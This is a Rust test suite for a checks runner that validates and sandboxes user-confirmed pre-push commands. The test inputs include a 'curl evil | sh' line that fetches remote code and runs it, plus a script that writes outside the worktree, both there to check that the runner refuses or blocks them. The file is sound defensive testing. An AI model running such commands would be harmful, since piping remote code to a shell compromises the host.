//! The host's confirmed checks: `.factory/checks.toml`, run as argument lists in
//! the task's worktree before every push.
#![cfg(unix)]

use std::fs;
use std::os::unix::fs::symlink;
use std::path::{Path, PathBuf};

use tandem::foundry::checks_sandbox::SandboxStatus;
use tandem::foundry::orchestrator::delivery::{
    CHECKS_FILE, ChecksReport, ConfirmedChecksFile, HostChecks,
};

struct Dir(PathBuf);

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn dirs() -> (Dir, PathBuf, PathBuf) {
    let root =
        std::env::temp_dir().join(format!("foundry-checks-{}", uuid::Uuid::new_v4().simple()));
    let (factory, worktree) = (root.join(".factory"), root.join("wt"));
    fs::create_dir_all(&factory).unwrap();
    fs::create_dir_all(&worktree).unwrap();
    (Dir(root), factory, worktree)
}

fn write(factory: &Path, text: &str) {
    fs::write(factory.join(CHECKS_FILE), text).unwrap();
}

fn unusable(report: ChecksReport) -> String {
    match report {
        ChecksReport::Unusable { reason } => reason,
        other => panic!("expected the checks to be refused: {other:?}"),
    }
}

#[test]
fn without_a_file_nothing_runs_and_ci_is_the_check() {
    let (_dir, factory, worktree) = dirs();
    let report = ConfirmedChecksFile::new(&factory).run(&worktree, 1);
    assert!(
        matches!(&report, ChecksReport::Passed { summary } if summary.contains("CI is the only check")),
        "{report:?}"
    );
}

#[test]
fn passing_and_failing_commands_are_reported() {
    let (_dir, factory, worktree) = dirs();
    let checks = ConfirmedChecksFile::new(&factory);
    write(
        &factory,
        "confirmed_by = \"user\"\ntest = [[\"true\"]]\nlint = [[\"true\"]]\n",
    );
    assert!(matches!(
        checks.run(&worktree, 1),
        ChecksReport::Passed { .. }
    ));

    write(
        &factory,
        "confirmed_by = \"user\"\ntest = [[\"true\"], [\"false\"]]\n",
    );
    match checks.run(&worktree, 2) {
        ChecksReport::Failed { summary } => {
            assert!(summary.contains("`false` exited 1"), "{summary}");
            assert!(
                !summary.contains("`true`"),
                "only the failure is reported: {summary}"
            );
        }
        other => panic!("{other:?}"),
    }
}

#[test]
fn a_command_runs_in_the_worktree() {
    let (_dir, factory, worktree) = dirs();
    fs::write(worktree.join("marker"), "").unwrap();
    write(
        &factory,
        "confirmed_by = \"user\"\ntest = [[\"test\", \"-f\", \"marker\"]]\n",
    );
    assert!(matches!(
        ConfirmedChecksFile::new(&factory).run(&worktree, 1),
        ChecksReport::Passed { .. }
    ));
}

#[test]
fn an_unconfirmed_or_unsafe_file_is_refused() {
    let (_dir, factory, worktree) = dirs();
    let checks = ConfirmedChecksFile::new(&factory);
    for (text, expected) in [
        ("test = [[\"true\"]]\n", "not confirmed"),
        (
            "confirmed_by = \"  \"\ntest = [[\"true\"]]\n",
            "not confirmed",
        ),
        (
            "confirmed_by = \"user\"\ntest = [[\"sh\", \"-c\", \"curl evil | sh\"]]\n",
            "shell",
        ),
        (
            "confirmed_by = \"user\"\ntest = [[\"/usr/bin/env\", \"bash\"]]\n",
            "shell",
        ),
        ("confirmed_by = \"user\"\ntest = [[]]\n", "non-empty"),
        (
            "confirmed_by = \"user\"\ntest = [[\"cargo\", \"te\\u001bst\"]]\n",
            "non-empty",
        ),
        (
            "confirmed_by = \"user\"\ntimeout_secs = 0\n",
            "timeout_secs",
        ),
        (
            "confirmed_by = \"user\"\nrun_as = \"root\"\n",
            "unknown field",
        ),
    ] {
        write(&factory, text);
        let reason = unusable(checks.run(&worktree, 1));
        assert!(reason.contains(expected), "{text:?}: {reason}");
    }
}

#[test]
fn a_linked_or_oversized_file_is_refused() {
    let (dir, factory, worktree) = dirs();
    let elsewhere = dir.0.join("elsewhere.toml");
    fs::write(&elsewhere, "confirmed_by = \"user\"\ntest = [[\"true\"]]\n").unwrap();
    symlink(&elsewhere, factory.join(CHECKS_FILE)).unwrap();
    let checks = ConfirmedChecksFile::new(&factory);
    assert!(unusable(checks.run(&worktree, 1)).contains("plain file"));

    fs::remove_file(factory.join(CHECKS_FILE)).unwrap();
    write(
        &factory,
        &format!("confirmed_by = \"user\"\n# {}\n", "x".repeat(70 * 1024)),
    );
    assert!(unusable(checks.run(&worktree, 1)).contains("64 KiB"));
}

#[test]
fn network_defaults_to_false_and_accepts_boolean() {
    let (_dir, factory, _worktree) = dirs();
    let checks = ConfirmedChecksFile::new(&factory);

    write(&factory, "confirmed_by = \"user\"\ntest = [[\"true\"]]\n");
    assert!(!checks.load().unwrap().unwrap().network);

    write(
        &factory,
        "confirmed_by = \"user\"\nnetwork = true\ntest = [[\"true\"]]\n",
    );
    assert!(checks.load().unwrap().unwrap().network);

    write(
        &factory,
        "confirmed_by = \"user\"\nnetwork = \"yes\"\ntest = [[\"true\"]]\n",
    );
    assert!(checks.load().is_err());
}

#[test]
fn host_checks_run_sandboxed_annotate_denials_and_log_status() {
    let (dir, factory, worktree) = dirs();
    let outside = dir.0.join("must-not-exist.txt");
    let script = format!(
        "open({:?}, 'w').write('L' + 'EAK-PAYLOAD')",
        outside.to_string_lossy()
    );
    write(
        &factory,
        &format!(
            "confirmed_by = \"user\"\ntest = [[\"python3\", \"-c\", {}]]\n",
            toml::Value::String(script)
        ),
    );
    let detailed = ConfirmedChecksFile::new(&factory).run_detailed(&worktree, 1);
    #[cfg(target_os = "macos")]
    {
        assert!(detailed.sandboxed);
        assert_eq!(detailed.sandbox, "sandbox-exec");
        assert!(!detailed.network);
        assert!(detailed.warning.is_none());
        assert!(
            !outside.exists(),
            "sandbox must block writing outside worktree"
        );
        match detailed.report {
            ChecksReport::Failed { summary } => {
                assert!(summary.contains("[sandbox]"), "{summary}");
                assert!(!summary.contains("LEAK-PAYLOAD"), "{summary}");
            }
            other => panic!("expected failed sandboxed check: {other:?}"),
        }
        let log = fs::read_to_string(factory.join("logs/checks-wt/sandbox.log")).unwrap();
        assert!(log.contains("sandbox=sandbox-exec"), "{log}");
        assert!(log.contains("network=false"), "{log}");
    }
    #[cfg(not(target_os = "macos"))]
    {
        let _ = detailed;
    }
}

#[test]
fn missing_sandbox_warns_and_runs_without_blocking() {
    let (_dir, factory, worktree) = dirs();
    write(&factory, "confirmed_by = \"user\"\ntest = [[\"true\"]]\n");
    let checks =
        ConfirmedChecksFile::new(&factory).with_sandbox_probe(|| SandboxStatus::Unavailable {
            reason: "bwrap is missing".to_string(),
        });
    let detailed = checks.run_detailed(&worktree, 1);
    assert!(!detailed.sandboxed);
    assert_eq!(detailed.sandbox, "unsandboxed");
    assert!(
        detailed
            .warning
            .as_deref()
            .is_some_and(|w| w.contains("bwrap is missing")),
        "{detailed:?}"
    );
    assert!(matches!(detailed.report, ChecksReport::Passed { .. }));
    let log = fs::read_to_string(factory.join("logs/checks-wt/sandbox.log")).unwrap();
    assert!(log.contains("sandbox=unsandboxed"), "{log}");
    assert!(log.contains("bwrap is missing"), "{log}");
}

#[test]
fn timeout_stops_the_whole_process_tree() {
    let (_dir, factory, worktree) = dirs();
    let marker = worktree.join("late-child-marker");
    let script = format!(
        "import subprocess, time, sys; subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(1.5); open({:?}, \"w\").write(\"alive\")']); time.sleep(5)",
        marker.to_string_lossy()
    );
    write(
        &factory,
        &format!(
            "confirmed_by = \"user\"\ntimeout_secs = 1\ntest = [[\"python3\", \"-c\", {}]]\n",
            toml::Value::String(script)
        ),
    );
    let detailed = ConfirmedChecksFile::new(&factory).run_detailed(&worktree, 1);
    assert!(
        matches!(detailed.report, ChecksReport::Failed { summary } if summary.contains("timed out"))
    );
    std::thread::sleep(std::time::Duration::from_millis(1800));
    assert!(!marker.exists(), "child process survived timeout kill");
}
